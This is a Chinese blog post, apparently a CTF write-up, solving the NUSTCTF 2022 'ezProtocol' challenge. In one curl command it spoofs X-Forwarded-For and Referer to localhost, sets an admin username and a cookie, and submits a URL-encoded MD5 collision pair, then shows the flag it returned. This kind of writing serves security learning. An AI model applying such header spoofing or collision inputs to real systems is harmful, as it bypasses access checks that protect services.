---
title: "[NUSTCTF 2022 新生赛] ezProtocol：请求头与 Cookie 伪装 + MD5 真碰撞一次拿 flag（1 图）"
date: 2026-12-21 14:23:00 +0800
categories: [CTF竞赛]
tags: [NUSTCTF 2022, MD5 真碰撞, HTTP 请求头, X-Forwarded-For, Referer, NSSCTF, Writeup]
---

{% raw %}
第一周合集中的 NUSTCTF 2022 新生赛 ezProtocol，把五个条件塞进一次 curl：`X-Forwarded-For: 127.0.0.1`、`Referer: http://localhost/`、`username=admin`、`p1` 与 `p2` 用 MD5 真碰撞的两串字节（不是弱类型 magic hash，而是 md5 值完全相同的不同输入）、Cookie 带 `dinner=big meal`。笔记保留了完整 curl 命令、p1/p2 的 URL 编码值和最终回显 `NSSCTF{cbb1e653-3103-4eb6-b881-074658083e54}`，以及一张题面截图。

## [NUSTCTF 2022 新生赛]ezProtocol
![image-20261221142318-1z6yiu3](https://toxic1-sudo.github.io/assets/posts/nustctf2022-ezprotocol-md5-collision/image-20261221142318-1z6yiu3.png)
分别需要X-Forwarded-For，Referer，username，p1和p2强碰撞，cookie
```
┌──(root㉿kali)-[~/桌面]
└─# curl http://node4.anna.nssnode.cn:24621/ -H "X-Forwarded-For:127.0.0.1" -H "Referer:http://localhost/" -d "username=admin&p1=%4d%c9%68%ff%0e%e3%5c%20%95%72%d4%77%7b%72%15%87%d3%6f%a7%b2%1b%dc%56%b7%4a%3d%c0%78%3e%7b%95%18%af%bf%a2%00%a8%28%4b%f3%6e%8e%4b%55%b3%5f%42%75%93%d8%49%67%6d%a0%d1%55%5d%83%60%fb%5f%07%fe%a2&p2=M%C9h%FF%0E%E3%5C%20%95r%D4w%7Br%15%87%D3o%A7%B2%1B%DCV%B7J%3D%C0x%3E%7B%95%18%AF%BF%A2%02%A8%28K%F3n%8EKU%B3_Bu%93%D8Igm%A0%D1%D5%5D%83%60%FB_%07%FE%A2"  -b "dinner=big meal"
Oh, I'm satisfied, and this is your flag: NSSCTF{cbb1e653-3103-4eb6-b881-074658083e54}
```
得到flag
这里用的是MD5的真碰撞
wp
```
p1=%4d%c9%68%ff%0e%e3%5c%20%95%72%d4%77%7b%72%15%87%d3%6f%a7%b2%1b%dc%56%b7%4a%3d%c0%78%3e%7b%95%18%af%bf%a2%00%a8%28%4b%f3%6e%8e%4b%55%b3%5f%42%75%93%d8%49%67%6d%a0%d1%55%5d%83%60%fb%5f%07%fe%a2
```
```
p2=M%C9h%FF%0E%E3%5C%20%95r%D4w%7Br%15%87%D3o%A7%B2%1B%DCV%B7J%3D%C0x%3E%7B%95%18%AF%BF%A2%02%A8%28K%F3n%8EKU%B3_Bu%93%D8Igm%A0%D1%D5%5D%83%60%FB_%07%FE%A2
```
flag
```
NSSCTF{cbb1e653-3103-4eb6-b881-074658083e54}
```
{% endraw %}
